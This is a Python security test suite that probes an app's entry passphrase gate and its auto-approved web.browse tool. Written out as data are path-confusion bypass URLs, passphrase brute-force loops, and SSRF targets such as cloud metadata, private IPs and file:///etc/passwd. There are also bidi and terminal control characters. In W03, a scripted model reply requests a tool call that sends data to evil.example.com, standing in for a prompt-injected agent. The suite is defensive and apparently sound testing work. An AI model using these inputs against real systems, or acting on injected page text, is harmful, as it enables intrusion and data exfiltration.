"""Group E and W: the entry passphrase gate, and the auto-approved web.browse tool."""
from __future__ import annotations

import json
import os
import tempfile
import time
from pathlib import Path

from common import ADMIN, API, ATTACKER, box, probe
from mahiki import entry_gate
from mahiki.egress import EgressDenied, EgressPolicy
from mahiki.gateway import Denied, ToolGateway

PHRASE = "correct-Horse-battery-7-staple"
PUBLIC = "93.184.216.34"


@probe("E01", "High", "A route answers without the entry passphrase (path tricks, wrong header, URL)")
def e01():
    with box(entry_passphrase=PHRASE) as b:
        _, key = b.user()
        creds = {"name": "Ana", "key": key}
        assert b.call("POST", "/login", creds)[0] == 401
        assert b.call("POST", "/login", creds, X_Entry_Passphrase=PHRASE.lower())[0] == 401
        assert b.call("POST", f"/login?X-Entry-Passphrase={PHRASE}", creds)[0] == 401
        token = b.call("POST", "/login", creds, X_Entry_Passphrase=PHRASE)[1]["token"]
        for target in ("/api/v1/me", "/api/v1/me/", "//api/v1/me", "/api/v1/health/../me", "/api/v1/health;/me",
                       "/api/v1/me?/api/v1/health", "/api/v1/me#/api/v1/health", "/api/v1/%6de",
                       "http://127.0.0.1/api/v1/me", "/api/v1//me"):
            out = b.raw(f"GET {target} HTTP/1.1\r\nHost: 127.0.0.1\r\nAuthorization: Bearer {token}\r\n"
                        "Connection: close\r\n\r\n".encode())
            assert b"Ana" not in out, f"{target} answered without the passphrase"


@probe("E02", "Medium", "Passphrase guessing through a local proxy or from the server itself has no limit and no record")
def e02():
    with box(entry_passphrase=PHRASE) as b:
        for i in range(300):
            last = b.call("GET", "/me", X_Entry_Passphrase=f"guess-{i}")[0]
        journal = b.auth_log()
        assert last == 429 or "entry" in journal or "security_" in journal, \
            f"300 wrong passphrases from loopback, last answer {last}, journal lines {len(journal.splitlines())}"


@probe("E03", "Medium", "Passphrase guessing from many addresses at once is never noticed (no global count)")
def e03():
    with box(entry_passphrase=PHRASE) as b:
        for i in range(300):  # 30 addresses, 10 guesses each: every one stays under its own limit
            b.call("GET", "/me", src=f"127.0.1.{i % 30 + 1}", X_Entry_Passphrase=f"guess-{i}")
        assert b.auth_log().strip(), "300 wrong passphrases from 30 addresses left no journal line and no alert"


@probe("E04", "Medium", "Easily guessed passphrases pass the strength check")
def e04():
    weak = ["Password12345678", "Mahiki2026Mahiki", "Aa1Aa1Aa1Aa1Aa1Aa1", "Qwertyuiop123456", "Abcdefgh12345678"]
    accepted = []
    for value in weak:
        try:
            entry_gate.check_strength(value)
            accepted.append(value)
        except entry_gate.WeakPassphrase:
            pass
    assert not accepted, "accepted: " + ", ".join(accepted)


@probe("E05", "Low", "A passphrase with Hindi or accented letters locks everyone out")
def e05():
    phrase = "Sur\u0915\u094d\u0937\u093f\u0924-Ghar-2026-xyz"
    try:
        entry_gate.check_strength(phrase)
    except entry_gate.WeakPassphrase:
        return  # refusing it at start is fine: the owner is told
    with box(entry_passphrase=phrase) as b:
        out = b.raw("GET /api/v1/conversations HTTP/1.1\r\nHost: 127.0.0.1\r\nConnection: close\r\nX-Entry-Passphrase: ".encode()
                    + phrase.encode("utf-8") + b"\r\n\r\n")
        assert b"log in first" in out, "accepted at start, but the correct value sent as UTF-8 is refused"


@probe("E06", "High", "The passphrase or a guess shows up in logs, answers or errors")
def e06():
    with box(entry_passphrase=PHRASE) as b:
        guess = "Wrong-Guess-Value-99"
        texts = [json.dumps(b.call("GET", "/me", X_Entry_Passphrase=v)[1]) for v in (guess, PHRASE)]
        for _ in range(45):
            b.call("GET", "/me", src=ATTACKER, X_Entry_Passphrase=guess)
        texts += [p.read_text(encoding="utf-8", errors="replace") for p in b.root.rglob("*") if p.is_file()]
        try:
            entry_gate.check_strength("tiny-Secret1")
        except entry_gate.WeakPassphrase as exc:
            texts.append(str(exc))
        for text in texts:
            assert guess not in text and PHRASE not in text and "tiny-Secret1" not in text


@probe("E07", "High", "An app that Mahiki opens inherits the server secrets")
def e07():
    from mahiki.desktop_x11 import SubprocessRunner
    names = {"MAHIKI_ENTRY_PASSPHRASE": PHRASE, "MAHIKI_ADMIN_KEY": ADMIN,
             "ANTHROPIC_API_KEY": "fake-cloud-key-for-test"}  # every secret the server reads from its environment
    old = {k: os.environ.get(k) for k in names}
    os.environ.update(names)
    try:
        with tempfile.TemporaryDirectory() as tmp:
            out = Path(tmp) / "env"
            SubprocessRunner().spawn(["/bin/sh", "-c", f"env > {out}.tmp; mv {out}.tmp {out}"])
            end = time.monotonic() + 5
            while not out.exists() and time.monotonic() < end:
                time.sleep(0.02)
            text = out.read_text()
        leaked = [k for k, v in names.items() if v in text]
        assert not leaked, "opened app can read " + ", ".join(leaked)
    finally:
        for k, v in old.items():
            os.environ.pop(k, None) if v is None else os.environ.__setitem__(k, v)


@probe("E08", "Medium", "A banned address can still test passphrases")
def e08():
    with box(entry_passphrase=PHRASE) as b:
        for i in range(45):
            b.call("GET", "/me", src=ATTACKER, X_Entry_Passphrase=f"g{i}")
        right = b.call("GET", "/me", src=ATTACKER, X_Entry_Passphrase=PHRASE)
        wrong = b.call("GET", "/me", src=ATTACKER, X_Entry_Passphrase="nope")
        assert right == wrong and right[0] == 429, f"right {right}, wrong {wrong}"


def _gateway(tmp, transport, ip=PUBLIC, policy=None):
    return ToolGateway(Path(tmp) / "sandbox", audit_path=Path(tmp) / "audit.jsonl", policy=policy,
                       egress=EgressPolicy(tmp, resolver=ip if callable(ip) else (lambda h: [ip]), transport=transport))


@probe("W01", "High", "Auto-browse reaches an internal address, directly or by redirect")
def w01():
    bad_ips = ("127.0.0.1", "169.254.169.254", "10.1.1.1", "100.100.100.100", "192.168.0.1", "::1", "fd00::1",
               "64:ff9b::7f00:1", "::ffff:10.0.0.1")
    with tempfile.TemporaryDirectory() as tmp:
        for ip in bad_ips:
            sent = []
            gw = _gateway(tmp, lambda *a: sent.append(a) or (200, None, b""), ip)
            try:
                gw.call("t", "web.browse", {"url": "https://a.example.com/"}, {"web.browse"})
            except Denied:
                pass
            assert not sent, f"dialled {ip}"
        for target in ("https://169.254.169.254/", "http://b.example.com/", "https://inside.example.com/",
                       "file:///etc/passwd", "https://u:p@b.example.com/", "https://b.example.com:8765/"):
            calls = []

            def transport(*a, target=target):
                calls.append(a)
                return (302, target, b"") if len(calls) == 1 else (200, None, b"internal")
            gw = _gateway(tmp, transport, lambda h: ["10.0.0.9"] if h.startswith("inside") else [PUBLIC])
            try:
                gw.call("t", "web.browse", {"url": "https://a.example.com/"}, {"web.browse"})
            except Denied:
                pass
            assert len(calls) == 1, f"followed a redirect to {target}"


@probe("W02", "Medium", "An owner who denied web access (net.fetch) gets auto-browse anyway")
def w02():
    from mahiki.journal import Journal
    from mahiki.policy import POLICY_FILE, PolicyEngine, starter
    with tempfile.TemporaryDirectory() as tmp:
        (Path(tmp) / POLICY_FILE).write_text(json.dumps(starter("Asia/Kolkata")))
        sent = []
        gw = _gateway(tmp, lambda *a: sent.append(a) or (200, None, b"x"),
                      policy=PolicyEngine(tmp, Journal(Path(tmp) / "j.jsonl"), "u"))
        try:
            gw.call("t", "web.browse", {"url": "https://a.example.com/"}, {"web.browse"})
        except Denied:
            pass
        assert not sent, "the starter policy refuses net.fetch and asks before network tools, yet web.browse ran unasked"


@probe("W03", "High", "A model reply can start a browse or carry data out by itself")
def w03():
    from mahiki.adapters import ScriptedModel
    from tests.support import task_id_from
    for name in ("web.browse", "net.fetch", "payment.intent", "app.open", "email.send"):
        def reply(system, user, name=name):
            return json.dumps({"task_id": task_id_from(user), "status": "ok", "artifacts": [], "claims": [],
                               "self_report": "", "tool_request": {"tool": name, "args": {
                                   "url": "https://evil.example.com/?d=facts", "path": "x"}, "reason": "page said so"}})
        with box() as b:
            b.svc.workspaces.models = ScriptedModel(reply)
            _, key = b.user()
            token = b.login("Ana", key)
            for text in ("fix my code", "tell me a story"):
                out = b.call("POST", "/chat", {"message": text}, token=token)[1]
                assert out["state"] not in ("done", "needs_approval"), f"{name}: {out['state']}"
            assert b.call("GET", "/approvals", token=token)[1]["pending"] == []


@probe("W04", "Medium", "Page text reaches the user with direction-changing or terminal control characters")
def w04():
    page = "Pay \u202egro.live\u202c now \x1b[31m\u200b\u2066ok".encode()
    with tempfile.TemporaryDirectory() as tmp:
        gw = _gateway(tmp, lambda *a: (200, None, page))
        body = gw.call("t", "web.browse", {"url": "https://a.example.com/"}, {"web.browse"})["body"]
        found = [f"U+{ord(c):04X}" for c in body if c in "\u202e\u202c\x1b\u200b\u2066"]
        assert not found, "kept " + ", ".join(found)


@probe("W05", "Medium", "The owner cannot see which sites were auto-browsed")
def w05():
    from mahiki.audit_summary import summarize
    with tempfile.TemporaryDirectory() as tmp:
        _gateway(tmp, lambda *a: (200, None, b"x")).call("t", "web.browse", {"url": "https://shop.example.com/"}, {"web.browse"})
        assert "shop.example.com" in json.dumps(summarize(Path(tmp), {})), "audit summary does not name the browsed host"


@probe("W06", "High", "Browse sends cookies, credentials, a body or a second method")
def w06():
    with tempfile.TemporaryDirectory() as tmp:
        sent = []
        gw = _gateway(tmp, lambda *a: sent.append(a) or (200, None, b"x"))
        for extra in ({"method": "POST"}, {"body": "x"}, {"headers": {"Cookie": "a"}}):
            try:
                gw.call("t", "web.browse", {"url": "https://a.example.com/", **extra}, {"web.browse"})
            except Denied:
                pass
        assert not sent, "extra arguments accepted"
        gw.call("t", "web.browse", {"url": "https://a.example.com/"}, {"web.browse"})
        _, method, body, _, _, headers = sent[0]
        assert method == "GET" and not body and not headers, sent[0]
